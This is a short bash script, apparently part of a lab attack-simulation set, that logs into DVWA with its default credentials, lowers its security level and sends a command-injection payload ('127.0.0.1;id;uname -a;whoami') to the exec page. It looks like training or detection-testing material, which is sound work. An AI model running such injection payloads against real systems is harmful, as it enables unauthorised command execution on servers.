#!/usr/bin/env bash
# T-05 (T1059.004): comando inyectado en DVWA exec. Payload LITERAL
# (evidencias/T-05/README.md:21, docs/bitacora.md:984); mecanismo de sesión
# RECONSTRUIDO (mismo login que T-04).
set -euo pipefail
source /vagrant-attacks/lib.sh
OBJETIVO="${1:?uso: T-05.sh <ip-victima>}"
guardar_destino "$OBJETIVO"

J=$(mktemp)
trap 'rm -f "$J"' EXIT
BASE="http://$OBJETIVO"

T=$(curl -s -c "$J" -b "$J" "$BASE/login.php" | sed -n 's/.*user_token. value=.\([0-9a-f]*\).*/\1/p')
curl -s -c "$J" -b "$J" -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$T" "$BASE/login.php"
curl -s -c "$J" -b "$J" -o /dev/null -d "security=low&seclev_submit=Submit" "$BASE/security.php"

echo "t_attack=$(date -u -Is)"
T=$(curl -s -c "$J" -b "$J" "$BASE/vulnerabilities/exec/" | sed -n 's/.*user_token. value=.\([0-9a-f]*\).*/\1/p')
curl -s -c "$J" -b "$J" -o /dev/null --data-urlencode "ip=127.0.0.1;id;uname -a;whoami" -d "Submit=Submit&user_token=$T" "$BASE/vulnerabilities/exec/"
echo "fin=$(date -u -Is)"
